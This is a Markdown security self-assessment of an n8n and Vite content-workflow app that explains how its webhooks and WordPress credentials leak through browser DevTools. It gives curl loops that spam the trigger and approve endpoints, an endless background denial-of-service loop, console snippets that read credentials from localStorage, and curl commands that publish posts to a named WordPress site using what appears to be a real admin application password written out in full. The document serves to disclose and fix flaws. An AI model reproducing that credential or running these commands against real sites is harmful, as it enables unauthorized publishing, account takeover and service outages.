# Security Analysis: How to Hack Your Own Site

## How an Attacker Would Find Your Webhooks

### Method 1: View Page Source / Browser DevTools (Easiest)

1. **Open your frontend:** http://localhost:3000
2. **Open Browser DevTools** (F12)
3. **Go to Network tab**
4. **Trigger a workflow** or approve content
5. **See the requests:**
   - `POST http://localhost:5678/webhook/trigger`
   - `POST http://localhost:5678/webhook/approve`
   - `POST http://localhost:5678/webhook/reject`
   - `GET http://localhost:5678/webhook/performance`

**Attack Vector:** All webhook URLs are visible in network requests!

### Method 2: View JavaScript Source Code

1. **Open DevTools** → **Sources** tab
2. **Find:** `n8nService.js` or search for "webhook"
3. **See:**
   ```javascript
   const N8N_WEBHOOK_BASE_URL = 'http://localhost:5678/webhook'
   // All endpoints are hardcoded:
   // /trigger, /approve, /reject, /status/:id, /performance
   ```

**Attack Vector:** All endpoints are in client-side JavaScript - anyone can see them!

### Method 3: Check Environment Variables (If Exposed)

1. **Check:** Browser console
2. **Type:** `import.meta.env` (Vite exposes this)
3. **See:** `VITE_N8N_WEBHOOK_URL` if set

**Attack Vector:** Environment variables starting with `VITE_` are exposed to the browser!

### Method 4: Inspect Built JavaScript Bundle

1. **Build the app:** `npm run build`
2. **Check:** `dist/assets/*.js`
3. **Search for:** "webhook", "/trigger", "/approve"
4. **Find:** All endpoints are in the bundled JavaScript

**Attack Vector:** Production builds expose all API endpoints!

## Attack Scenarios

### Attack 1: Spam Trigger Endpoint

**What attacker would do:**
```bash
# Spam trigger endpoint
for i in {1..1000}; do
  curl -X POST http://localhost:5678/webhook/trigger \
    -H "Content-Type: application/json" \
    -d '{
      "type": "manual",
      "data": {
        "keywords": ["spam"],
        "trends": ["attack"],
        "brief": "Spam content",
        "contentType": "article"
      }
    }'
done
```

**Impact:**
- Overwhelms n8n with requests
- Creates thousands of fake content items
- Fills up your review queue
- Could crash n8n if not rate-limited

### Attack 2: Spam Approve Endpoint (More Dangerous!)

**What attacker would do:**
```bash
# Spam approve with fake content
for i in {1..100}; do
  curl -X POST http://localhost:5678/webhook/approve \
    -H "Content-Type: application/json" \
    -d "{
      \"contentId\": \"$i\",
      \"content\": {
        \"id\": \"$i\",
        \"title\": \"SPAM POST $i\",
        \"content\": \"This is spam content\",
        \"formats\": {
          \"website\": {
            \"title\": \"SPAM POST $i\",
            \"body\": \"Spam content\",
            \"metaDescription\": \"Spam\",
            \"tags\": \"spam\",
            \"category\": \"1\"
          }
        },
        \"distribution\": {
          \"website\": {
            \"enabled\": true,
            \"url\": \"https://onfa.us\",
            \"endpoint\": \"/wp-json/wp/v2/posts\",
            \"apiKey\": \"admin\",
            \"apiToken\": \"oDafEcE0IOw&&W)L5j\$bOw(I\",
            \"category\": \"1\"
          }
        }
      }
    }"
done
```

**Impact:**
- **Posts spam directly to your WordPress site!**
- Could post hundreds of spam posts
- Your WordPress credentials are exposed in frontend code!
- Attacker could extract your WordPress credentials from network requests

### Attack 3: Extract WordPress Credentials

**What attacker would do:**
1. **Open DevTools** → **Application** → **Local Storage**
2. **Find:** `content-workflow-settings`
3. **See:**
   ```json
   {
     "website": {
       "apiKey": "admin",
       "apiToken": "oDafEcE0IOw&&W)L5j$bOw(I",
       "url": "https://onfa.us"
     }
   }
   ```
4. **Now attacker has:**
   - Your WordPress username
   - Your WordPress Application Password
   - Your WordPress URL

**Impact:**
- Attacker can post directly to WordPress
- Attacker can modify/delete posts
- Full WordPress access!

### Attack 4: Denial of Service (DoS)

**What attacker would do:**
```bash
# Overwhelm n8n with requests
while true; do
  curl -X POST http://localhost:5678/webhook/trigger \
    -H "Content-Type: application/json" \
    -d '{"type":"manual","data":{"keywords":["dos"],"brief":"attack"}}' &
done
```

**Impact:**
- n8n becomes unresponsive
- Legitimate users can't use the system
- Could crash n8n server

## Current Vulnerabilities

### 🔴 Critical Issues

1. **No Authentication**
   - Anyone can call webhooks
   - No API keys or tokens required
   - No rate limiting

2. **WordPress Credentials Exposed**
   - Stored in browser LocalStorage
   - Visible in DevTools
   - Sent in network requests (visible)
   - Anyone can extract them

3. **No Input Validation**
   - Attacker can send malicious data
   - Could inject code or cause errors
   - No sanitization

4. **No Rate Limiting**
   - Can spam endpoints infinitely
   - No protection against DoS

5. **Endpoints Publicly Discoverable**
   - All endpoints in client-side code
   - Easy to find via DevTools
   - No obfuscation

### 🟡 Medium Issues

1. **Error Messages Leak Information**
   - Error responses might reveal system details
   - Could help attacker understand system

2. **No Request Signing**
   - Can't verify request authenticity
   - Easy to forge requests

## How to Test These Attacks Yourself

### Test 1: Find Webhook URL

```javascript
// In browser console (F12)
// Check what webhook URL is being used
console.log(import.meta.env.VITE_N8N_WEBHOOK_URL || 'http://localhost:5678/webhook')
```

### Test 2: Extract WordPress Credentials

```javascript
// In browser console
const settings = localStorage.getItem('content-workflow-settings')
console.log('WordPress Credentials:', JSON.parse(settings))
```

### Test 3: Spam Trigger Endpoint

```bash
# In terminal
for i in {1..10}; do
  curl -X POST http://localhost:5678/webhook/trigger \
    -H "Content-Type: application/json" \
    -d '{"type":"manual","data":{"keywords":["test"],"brief":"spam test"}}'
  echo "Request $i sent"
done
```

### Test 4: Direct WordPress Attack

```bash
# Use extracted credentials to post directly
curl -X POST https://onfa.us/wp-json/wp/v2/posts \
  -u "admin:oDafEcE0IOw&&W)L5j$bOw(I" \
  -H "Content-Type: application/json" \
  -d '{
    "title": "Hacked Post",
    "content": "This post was created via API",
    "status": "publish",
    "categories": [1]
  }'
```

## What Information is Exposed

### In Browser DevTools:
- ✅ Webhook base URL
- ✅ All endpoint paths (`/trigger`, `/approve`, etc.)
- ✅ WordPress URL
- ✅ WordPress username
- ✅ WordPress Application Password
- ✅ Category IDs
- ✅ All settings stored in LocalStorage

### In Network Tab:
- ✅ All API requests/responses
- ✅ Request payloads (including credentials)
- ✅ Response data
- ✅ Error messages

### In Source Code:
- ✅ All endpoint URLs
- ✅ Default webhook URL
- ✅ Code structure

## Real-World Attack Scenario

1. **Attacker visits your site**
2. **Opens DevTools** (F12)
3. **Goes to Network tab**
4. **Sees:** `POST http://localhost:5678/webhook/approve`
5. **Inspects request payload**
6. **Finds:** WordPress credentials in `content.distribution.website`
7. **Extracts credentials**
8. **Posts spam directly to WordPress:**
   ```bash
   curl -X POST https://onfa.us/wp-json/wp/v2/posts \
     -u "admin:oDafEcE0IOw&&W)L5j$bOw(I" \
     -d '{"title":"Spam","content":"Hacked","status":"publish"}'
   ```
9. **Your WordPress site is compromised!**

## Summary

**Current Security Level: 🔴 NONE**

- No authentication on webhooks
- Credentials exposed in frontend
- No rate limiting
- No input validation
- Endpoints publicly discoverable

**An attacker could:**
- ✅ Find all webhook URLs in 30 seconds
- ✅ Extract WordPress credentials in 1 minute
- ✅ Spam your endpoints
- ✅ Post directly to WordPress
- ✅ Crash your n8n server

This is a **critical security vulnerability** that needs to be fixed before production!
